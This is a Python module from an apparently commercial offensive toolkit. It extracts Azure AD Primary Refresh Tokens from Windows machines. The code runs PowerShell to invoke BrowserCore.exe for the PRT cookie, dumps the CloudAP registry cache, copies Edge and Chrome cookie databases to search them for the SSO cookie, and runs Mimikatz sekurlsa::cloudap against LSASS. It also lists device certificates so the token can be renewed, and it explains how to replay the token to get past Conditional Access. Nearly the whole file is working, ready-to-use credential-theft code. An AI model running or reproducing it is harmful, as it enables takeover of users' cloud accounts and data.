"""
winxploit.modules.ad.azure.prt_theft - PRT Extraction and Abuse
=================================================================

Extracts Primary Refresh Tokens from Azure AD joined/hybrid joined
Windows machines for cloud resource access.

Methods:
1. ROADtoken: Extract PRT cookie from lsass via CloudAP plugin
2. Browser cookie: Extract PRT SSO cookie from browser session
3. Device certificate: Extract device cert for PRT renewal
4. Mimikatz: Use sekurlsa::cloudap to dump PRT

The PRT can be used to:
- Access Azure AD resources as the user
- Request access tokens for Microsoft Graph, Azure RM, etc.
- Bypass Conditional Access device compliance checks

MITRE ATT&CK: T1528 (Steal Application Access Token)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import CheckResult, ModuleResult
from winxploit.utils.locale import sanitize_command_arg

_logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# dsregcmd fields that indicate Azure AD join state.
_DSREG_JOIN_FIELD = "AzureAdJoined"
_DSREG_PRT_FIELD = "AzureAdPrt"
_DSREG_PRT_TIME_FIELD = "AzureAdPrtUpdateTime"
_DSREG_DEVICE_ID_FIELD = "DeviceId"
_DSREG_TENANT_FIELD = "TenantId"

# BrowserCore.exe path (used by ROADtoken).
_BROWSER_CORE_PATH = (
    r"C:\Windows\BrowserCore\BrowserCore.exe"
)

# Chrome PRT cookie database paths.
_CHROME_COOKIE_PATHS = [
    r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Cookies",
    r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Network\Cookies",
]

# Edge PRT cookie database paths.
_EDGE_COOKIE_PATHS = [
    r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Cookies",
    r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Network\Cookies",
]

# PRT SSO cookie name.
_PRT_COOKIE_NAME = "x-ms-RefreshTokenCredential"

# CloudAP plugin registry key.
_CLOUDAP_REGISTRY = r"HKLM\SOFTWARE\Microsoft\IdentityStore\Cache"

# Device certificate store.
_DEVICE_CERT_STORE = "Cert:\\LocalMachine\\My"

# Methods available for PRT extraction.
_VALID_METHODS = ("roadtoken", "browser", "mimikatz", "all")

# Mimikatz CloudAP command.
_MIMIKATZ_CLOUDAP_CMD = "sekurlsa::cloudap"


class PRTTheftModule(BaseModule):
    """Extract Primary Refresh Tokens from Azure AD joined machines.

    Supports multiple extraction methods including BrowserCore.exe
    interaction, browser cookie extraction, and Mimikatz CloudAP
    plugin dumping.

    Typical usage::

        use ad/azure/prt_theft
        set SESSION 1
        set METHOD roadtoken
        set OUTPUT_DIR C:\\loot
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/azure/prt_theft"
    description = (
        "Extract Primary Refresh Tokens (PRT) from Azure AD joined "
        "machines for cloud resource access and Conditional Access bypass"
    )
    authors = [
        "Dirk-jan Mollema (@_dirkjan)",
        "Lee Christensen (@tifkin_)",
        "Benjamin Delpy (@gentilkiwi)",
        "Hackchive Labs",
    ]
    references = [
        "https://dirkjanm.io/abusing-azure-ad-sso-with-the-primary-refresh-token/",
        "https://posts.specterops.io/requesting-azure-ad-request-tokens-on-azure-ad-joined-machines-for-browser-sso-2b0409caad30",
        "https://github.com/dirkjanm/ROADtools",
        "https://attack.mitre.org/techniques/T1528/",
    ]
    mitre_attack = ["T1528"]
    target_os = ["Windows"]
    required_privileges = ["LOCAL_ADMIN"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "LSASS memory access (CloudAP plugin)",
        "BrowserCore.exe invocation",
        "Browser cookie database file access",
        "Certificate store enumeration",
        "Mimikatz execution (if mimikatz method used)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session ID to the target Azure AD joined machine",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="METHOD",
            description="Extraction method: roadtoken, browser, mimikatz, or all",
            option_type=OptionType.ENUM,
            required=True,
            default="all",
            choices=list(_VALID_METHODS),
        )
        self.register_option(
            name="OUTPUT_DIR",
            description="Directory to save extracted PRT data",
            option_type=OptionType.PATH,
            required=False,
            default="C:\\Windows\\Temp",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify machine is Azure AD joined and PRT is present."""
        try:
            result = await session.execute("dsregcmd /status")
            raw = result if isinstance(result, str) else result.stdout

            azure_joined = False
            prt_present = False

            for line in raw.splitlines():
                line = line.strip()
                if line.startswith(f"{_DSREG_JOIN_FIELD}"):
                    if ":" in line:
                        value = line.split(":", 1)[1].strip()
                        azure_joined = value.upper() == "YES"
                elif line.startswith(f"{_DSREG_PRT_FIELD}"):
                    if ":" in line and "UpdateTime" not in line:
                        value = line.split(":", 1)[1].strip()
                        prt_present = value.upper() == "YES"

            if azure_joined and prt_present:
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        "Machine is Azure AD joined and PRT is present. "
                        "Token extraction should be possible with local admin."
                    ),
                )

            if azure_joined and not prt_present:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "Machine is Azure AD joined but no PRT detected. "
                        "A user may need to be logged in interactively."
                    ),
                    requirements=["Interactive user session with Azure AD authentication"],
                )

            return CheckResult(
                vulnerable=False,
                confidence=0.9,
                details="Machine is not Azure AD joined -- PRT extraction not applicable",
                requirements=["Azure AD joined or hybrid joined machine"],
            )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"dsregcmd check failed: {exc}",
                requirements=["Active session to target machine"],
            )

    async def run(self, session: Any) -> ModuleResult:
        """Extract PRT using the selected method."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []

        method = self.get_option("METHOD")
        output_dir = sanitize_command_arg(self.get_option("OUTPUT_DIR"))

        output_lines.append("=" * 72)
        output_lines.append("  Primary Refresh Token (PRT) Extraction")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Method:     {method}")
        output_lines.append(f"  Output dir: {output_dir}")
        output_lines.append("")

        structured: dict[str, Any] = {
            "method": method,
            "output_dir": output_dir,
            "prt_cookie": None,
            "session_key": None,
            "device_certificate": None,
            "browser_cookies": [],
            "device_info": {},
        }

        try:
            # --- Gather device info first ---
            output_lines.append("[*] Gathering Azure AD device information ...")
            output_lines.append("")
            await self._gather_device_info(session, output_lines, structured)

            # --- ROADtoken method ---
            if method in ("roadtoken", "all"):
                output_lines.append("[*] Method: ROADtoken (BrowserCore.exe / CloudAP) ...")
                output_lines.append("")
                await self._extract_roadtoken(session, output_dir, output_lines, structured)

            # --- Browser cookie method ---
            if method in ("browser", "all"):
                output_lines.append("[*] Method: Browser PRT SSO cookie extraction ...")
                output_lines.append("")
                await self._extract_browser_cookie(session, output_dir, output_lines, structured)

            # --- Mimikatz method ---
            if method in ("mimikatz", "all"):
                output_lines.append("[*] Method: Mimikatz sekurlsa::cloudap ...")
                output_lines.append("")
                await self._extract_mimikatz(session, output_dir, output_lines, structured)

            # --- Device certificate extraction ---
            output_lines.append("[*] Extracting device certificate for PRT renewal ...")
            output_lines.append("")
            await self._extract_device_cert(session, output_dir, output_lines, structured)

            # --- Summary ---
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  PRT EXTRACTION RESULTS")
            output_lines.append("=" * 72)

            if structured.get("prt_cookie"):
                output_lines.append("  PRT cookie:           EXTRACTED")
            else:
                output_lines.append("  PRT cookie:           Not extracted")

            if structured.get("session_key"):
                output_lines.append("  Session key:          EXTRACTED")
            else:
                output_lines.append("  Session key:          Not extracted")

            if structured.get("device_certificate"):
                output_lines.append("  Device certificate:   EXTRACTED")
            else:
                output_lines.append("  Device certificate:   Not extracted")

            n_cookies = len(structured.get("browser_cookies", []))
            if n_cookies:
                output_lines.append(f"  Browser PRT cookies:  {n_cookies} found")

            output_lines.append("")
            output_lines.append("  Usage:")
            output_lines.append(
                "    - Use PRT cookie with roadtx to request access tokens"
            )
            output_lines.append(
                "    - roadtx auth --prt-cookie <cookie> --resource https://graph.microsoft.com"
            )
            output_lines.append(
                "    - Use device cert to renew PRT without user interaction"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            _logger.error("PRT extraction failed: %s", exc)
            return ModuleResult.failure(
                error=f"PRT extraction failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            mitre_techniques_used=["T1528"],
            next_recommended=[
                "ad/azure/managed_identity",
                "ad/azure/aadc_exploit",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Device info gathering
    # ======================================================================

    async def _gather_device_info(
        self,
        session: Any,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Gather Azure AD device registration information."""
        try:
            result = await session.execute("dsregcmd /status")
            raw = result if isinstance(result, str) else result.stdout

            device_info: dict[str, str] = {}
            fields_of_interest = [
                "AzureAdJoined", "DomainJoined", "DeviceId",
                "Thumbprint", "TenantId", "TenantName",
                "AzureAdPrt", "AzureAdPrtUpdateTime",
                "AzureAdPrtAuthority",
            ]

            for line in raw.splitlines():
                line = line.strip()
                for field_name in fields_of_interest:
                    if line.startswith(field_name) and ":" in line:
                        value = line.split(":", 1)[1].strip()
                        device_info[field_name] = value

            structured["device_info"] = device_info

            for key, value in device_info.items():
                output_lines.append(f"  [+] {key}: {value}")

        except Exception as exc:
            output_lines.append(f"  [!] Device info gathering error: {exc}")

        output_lines.append("")

    # ======================================================================
    # ROADtoken extraction
    # ======================================================================

    async def _extract_roadtoken(
        self,
        session: Any,
        output_dir: str,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Extract PRT via BrowserCore.exe or direct CloudAP interaction.

        BrowserCore.exe is a helper that Edge/Chrome use to obtain PRT
        SSO cookies.  By invoking it directly, we can extract the PRT
        cookie without browser involvement.
        """
        safe_output_dir = sanitize_command_arg(output_dir)

        # Check if BrowserCore.exe exists.
        ps_check = (
            f"if (Test-Path '{_BROWSER_CORE_PATH}') {{ Write-Output 'BC_EXISTS' }} "
            f"else {{ Write-Output 'BC_MISSING' }}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_check}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "BC_MISSING" in raw:
                output_lines.append(
                    f"  [-] BrowserCore.exe not found at {_BROWSER_CORE_PATH}"
                )
                output_lines.append("  [*] Attempting direct CloudAP plugin method ...")

                # Fallback: Direct CloudAP registry extraction.
                await self._extract_cloudap_registry(
                    session, safe_output_dir, output_lines, structured,
                )
                return

            output_lines.append(f"  [+] BrowserCore.exe found at {_BROWSER_CORE_PATH}")

            # Invoke BrowserCore.exe to get PRT cookie.
            # BrowserCore.exe reads from stdin and writes JSON to stdout.
            # The request format: {"method":"GetCookies","uri":"https://login.microsoftonline.com/","sender":"edge"}
            bc_input = (
                '{"method":"GetCookies",'
                '"uri":"https://login.microsoftonline.com/",'
                '"sender":"edge"}'
            )

            ps_bc = (
                f"$pinfo = New-Object System.Diagnostics.ProcessStartInfo; "
                f"$pinfo.FileName = '{_BROWSER_CORE_PATH}'; "
                f"$pinfo.RedirectStandardInput = $true; "
                f"$pinfo.RedirectStandardOutput = $true; "
                f"$pinfo.UseShellExecute = $false; "
                f"$pinfo.CreateNoWindow = $true; "
                f"$proc = [System.Diagnostics.Process]::Start($pinfo); "
                f"$proc.StandardInput.WriteLine('{bc_input}'); "
                f"$proc.StandardInput.Close(); "
                f"$output = $proc.StandardOutput.ReadToEnd(); "
                f"$proc.WaitForExit(5000); "
                f"Write-Output $output"
            )

            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_bc}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if _PRT_COOKIE_NAME in raw:
                output_lines.append("  [+] PRT cookie extracted via BrowserCore.exe!")
                structured["prt_cookie"] = raw.strip()

                # Save to file.
                save_path = f"{safe_output_dir}\\prt_cookie.json"
                ps_save = (
                    f"Set-Content -Path '{save_path}' "
                    f"-Value '{raw.strip()}' -Force"
                )
                await session.execute(
                    f'powershell.exe -NoProfile -NonInteractive -Command "{ps_save}"'
                )
                output_lines.append(f"  [+] PRT cookie saved to {save_path}")
            else:
                output_lines.append(
                    "  [-] BrowserCore.exe did not return a PRT cookie"
                )
                output_lines.append("  [*] Falling back to CloudAP registry method ...")
                await self._extract_cloudap_registry(
                    session, safe_output_dir, output_lines, structured,
                )

        except Exception as exc:
            output_lines.append(f"  [!] ROADtoken extraction error: {exc}")
            _logger.debug("ROADtoken extraction failed: %s", exc, exc_info=True)

        output_lines.append("")

    async def _extract_cloudap_registry(
        self,
        session: Any,
        output_dir: str,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Extract PRT data from CloudAP cache in the registry.

        The CloudAP SSO plugin stores cached tokens and keys under
        the IdentityStore registry hive.
        """
        try:
            ps_cache = (
                f"Get-ChildItem '{_CLOUDAP_REGISTRY}' -Recurse "
                f"-ErrorAction SilentlyContinue | "
                f"ForEach-Object {{ "
                f"Write-Output \"REGKEY:$($_.Name)\"; "
                f"$_.GetValueNames() | ForEach-Object {{ "
                f"$val = (Get-ItemProperty -Path $_.PSPath -Name $_ -ErrorAction SilentlyContinue).$_; "
                f"Write-Output \"  VALUE:$_=$val\" "
                f"}} }}"
            )

            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_cache}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "REGKEY:" in raw:
                output_lines.append(
                    "  [+] CloudAP identity cache entries found"
                )
                # Count entries.
                entry_count = raw.count("REGKEY:")
                output_lines.append(f"      Cache entries: {entry_count}")
            else:
                output_lines.append(
                    "  [-] No CloudAP cache entries found in registry"
                )

        except Exception as exc:
            output_lines.append(f"  [!] CloudAP registry extraction error: {exc}")
            _logger.debug("CloudAP registry failed: %s", exc, exc_info=True)

    # ======================================================================
    # Browser cookie extraction
    # ======================================================================

    async def _extract_browser_cookie(
        self,
        session: Any,
        output_dir: str,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Extract PRT SSO cookie from Edge and Chrome browser sessions.

        The ``x-ms-RefreshTokenCredential`` cookie is set by the browser
        when Azure AD SSO is active.  This cookie contains the PRT and
        can be replayed from another machine.
        """
        safe_output_dir = sanitize_command_arg(output_dir)
        all_paths = [
            ("Edge", _EDGE_COOKIE_PATHS),
            ("Chrome", _CHROME_COOKIE_PATHS),
        ]

        for browser_name, cookie_paths in all_paths:
            output_lines.append(f"  [*] Checking {browser_name} cookie databases ...")

            for cookie_path in cookie_paths:
                ps_check = (
                    f"$expanded = [Environment]::ExpandEnvironmentVariables('{cookie_path}'); "
                    f"if (Test-Path $expanded) {{ "
                    f"Write-Output \"DB_FOUND:$expanded\" }} "
                    f"else {{ Write-Output 'DB_MISSING' }}"
                )

                try:
                    result = await session.execute(
                        f'powershell.exe -NoProfile -NonInteractive -Command "{ps_check}"'
                    )
                    raw = result if isinstance(result, str) else result.stdout

                    if "DB_MISSING" in raw:
                        continue

                    db_path = ""
                    for line in raw.splitlines():
                        if line.strip().startswith("DB_FOUND:"):
                            db_path = line.split(":", 1)[1].strip()
                            break

                    if not db_path:
                        continue

                    output_lines.append(f"  [+] {browser_name} cookie DB found: {db_path}")

                    # Copy the DB to avoid lock issues.
                    copy_path = f"{safe_output_dir}\\{browser_name.lower()}_cookies.db"
                    ps_copy = (
                        f"Copy-Item -Path '{db_path}' -Destination '{copy_path}' "
                        f"-Force -ErrorAction SilentlyContinue; "
                        f"if (Test-Path '{copy_path}') {{ Write-Output 'COPY_OK' }} "
                        f"else {{ Write-Output 'COPY_FAIL' }}"
                    )

                    result = await session.execute(
                        f'powershell.exe -NoProfile -NonInteractive -Command "{ps_copy}"'
                    )
                    raw = result if isinstance(result, str) else result.stdout

                    if "COPY_OK" not in raw:
                        output_lines.append(
                            f"  [-] Could not copy {browser_name} cookie DB (browser may be locked)"
                        )
                        continue

                    output_lines.append(f"  [+] Cookie DB copied to {copy_path}")

                    # Query for PRT cookie using SQLite.
                    ps_query = (
                        f"try {{ "
                        f"Add-Type -Path 'C:\\Windows\\System32\\System.Data.SQLite.dll' "
                        f"-ErrorAction SilentlyContinue; "
                        f"$conn = New-Object System.Data.SQLite.SQLiteConnection; "
                        f"$conn.ConnectionString = 'Data Source={copy_path}'; "
                        f"$conn.Open(); "
                        f"$cmd = $conn.CreateCommand(); "
                        f"$cmd.CommandText = \"SELECT host_key, name, encrypted_value FROM cookies "
                        f"WHERE name = '{_PRT_COOKIE_NAME}'\"; "
                        f"$reader = $cmd.ExecuteReader(); "
                        f"while ($reader.Read()) {{ "
                        f"Write-Output \"COOKIE:$($reader['host_key']):$($reader['name'])\" "
                        f"}}; "
                        f"$conn.Close() "
                        f"}} catch {{ Write-Output \"SQLITE_ERROR:$($_.Exception.Message)\" }}"
                    )

                    result = await session.execute(
                        f'powershell.exe -NoProfile -NonInteractive -Command "{ps_query}"'
                    )
                    raw = result if isinstance(result, str) else result.stdout

                    for line in raw.splitlines():
                        line = line.strip()
                        if line.startswith("COOKIE:"):
                            parts = line.split(":")
                            host = parts[1] if len(parts) > 1 else "unknown"
                            structured["browser_cookies"].append({
                                "browser": browser_name,
                                "host": host,
                                "cookie_name": _PRT_COOKIE_NAME,
                                "db_copy_path": copy_path,
                            })
                            output_lines.append(
                                f"  [+] PRT SSO cookie found in {browser_name}! Host: {host}"
                            )

                    if "SQLITE_ERROR" in raw:
                        output_lines.append(
                            f"  [-] SQLite query failed for {browser_name}: "
                            f"try manual extraction with sqlite3"
                        )

                except Exception as exc:
                    output_lines.append(
                        f"  [!] {browser_name} cookie extraction error: {exc}"
                    )
                    _logger.debug(
                        "%s cookie extraction failed: %s",
                        browser_name, exc, exc_info=True,
                    )

        output_lines.append("")

    # ======================================================================
    # Mimikatz extraction
    # ======================================================================

    async def _extract_mimikatz(
        self,
        session: Any,
        output_dir: str,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Extract PRT via Mimikatz sekurlsa::cloudap command.

        Reads CloudAP cached credentials from LSASS process memory
        including the PRT, session key, and key derivation context.
        """
        safe_output_dir = sanitize_command_arg(output_dir)

        # Document the mimikatz command to run.
        output_lines.append(f"  [*] Mimikatz command: {_MIMIKATZ_CLOUDAP_CMD}")
        output_lines.append("")

        # Try to execute mimikatz if available in path or common locations.
        mimi_paths = [
            "mimikatz.exe",
            r"C:\Tools\mimikatz.exe",
            r"C:\Windows\Temp\mimikatz.exe",
        ]

        for mimi_path in mimi_paths:
            safe_path = sanitize_command_arg(mimi_path)

            ps_check = (
                f"if (Test-Path '{safe_path}') {{ Write-Output 'MIMI_FOUND' }} "
                f"else {{ Write-Output 'MIMI_MISSING' }}"
            )

            try:
                result = await session.execute(
                    f'powershell.exe -NoProfile -NonInteractive -Command "{ps_check}"'
                )
                raw = result if isinstance(result, str) else result.stdout

                if "MIMI_FOUND" not in raw:
                    continue

                output_lines.append(f"  [+] Mimikatz found at {safe_path}")

                # Execute mimikatz with cloudap module.
                mimi_cmd = (
                    f'"{safe_path}" "privilege::debug" '
                    f'"{_MIMIKATZ_CLOUDAP_CMD}" "exit"'
                )

                result = await session.execute(mimi_cmd)
                raw = result if isinstance(result, str) else result.stdout

                # Parse mimikatz output for PRT data.
                if "prt" in raw.lower() or "cloudap" in raw.lower():
                    output_lines.append("  [+] Mimikatz CloudAP output captured")

                    # Save full output.
                    save_path = f"{safe_output_dir}\\mimikatz_cloudap.txt"
                    ps_save = (
                        f"Set-Content -Path '{save_path}' "
                        f"-Value @'\n{raw}\n'@ -Force"
                    )
                    await session.execute(
                        f'powershell.exe -NoProfile -NonInteractive -Command "{ps_save}"'
                    )
                    output_lines.append(f"  [+] Output saved to {save_path}")

                    # Extract key fields.
                    for line in raw.splitlines():
                        line = line.strip()
                        if "prt" in line.lower() and ":" in line:
                            output_lines.append(f"      {line}")
                        elif "key" in line.lower() and ":" in line:
                            output_lines.append(f"      {line}")
                            if "session" in line.lower():
                                structured["session_key"] = line.split(":", 1)[1].strip()

                    structured["prt_cookie"] = structured.get("prt_cookie") or "extracted_via_mimikatz"
                else:
                    output_lines.append(
                        "  [-] Mimikatz did not return CloudAP data "
                        "(may require SYSTEM privileges)"
                    )

                # Found and executed mimikatz, no need to check other paths.
                break

            except Exception as exc:
                output_lines.append(f"  [!] Mimikatz execution error: {exc}")
                _logger.debug("Mimikatz execution failed: %s", exc, exc_info=True)
        else:
            output_lines.append("  [-] Mimikatz not found in common locations")
            output_lines.append(
                f"  [*] Manual command: mimikatz.exe \"privilege::debug\" "
                f"\"{_MIMIKATZ_CLOUDAP_CMD}\" \"exit\""
            )

        output_lines.append("")

    # ======================================================================
    # Device certificate extraction
    # ======================================================================

    async def _extract_device_cert(
        self,
        session: Any,
        output_dir: str,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Extract Azure AD device certificate for PRT renewal.

        The device certificate is used to authenticate the device to
        Azure AD and can be used to request new PRTs without user
        interaction.
        """
        safe_output_dir = sanitize_command_arg(output_dir)

        ps_cert = (
            f"Get-ChildItem {_DEVICE_CERT_STORE} -ErrorAction SilentlyContinue | "
            f"Where-Object {{ $_.Issuer -like '*MS-Organization-Access*' -or "
            f"$_.Subject -like '*Azure*' -or "
            f"$_.EnhancedKeyUsageList.FriendlyName -contains 'Client Authentication' }} | "
            f"ForEach-Object {{ "
            f"Write-Output \"CERT:$($_.Thumbprint):$($_.Subject):$($_.NotAfter):$($_.Issuer)\" "
            f"}}"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_cert}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            certs_found = False
            for line in raw.splitlines():
                line = line.strip()
                if line.startswith("CERT:"):
                    parts = line.split(":", 4)
                    if len(parts) >= 4:
                        thumbprint = parts[1]
                        subject = parts[2]
                        expiry = parts[3]
                        issuer = parts[4] if len(parts) > 4 else ""

                        output_lines.append(f"  [+] Device certificate found:")
                        output_lines.append(f"      Thumbprint: {thumbprint}")
                        output_lines.append(f"      Subject:    {subject}")
                        output_lines.append(f"      Expires:    {expiry}")
                        output_lines.append(f"      Issuer:     {issuer}")

                        structured["device_certificate"] = {
                            "thumbprint": thumbprint,
                            "subject": subject,
                            "expiry": expiry,
                            "issuer": issuer,
                        }
                        certs_found = True

            if not certs_found:
                output_lines.append(
                    "  [-] No Azure AD device certificates found in LocalMachine store"
                )

        except Exception as exc:
            output_lines.append(f"  [!] Device certificate extraction error: {exc}")
            _logger.debug("Device cert extraction failed: %s", exc, exc_info=True)

        output_lines.append("")
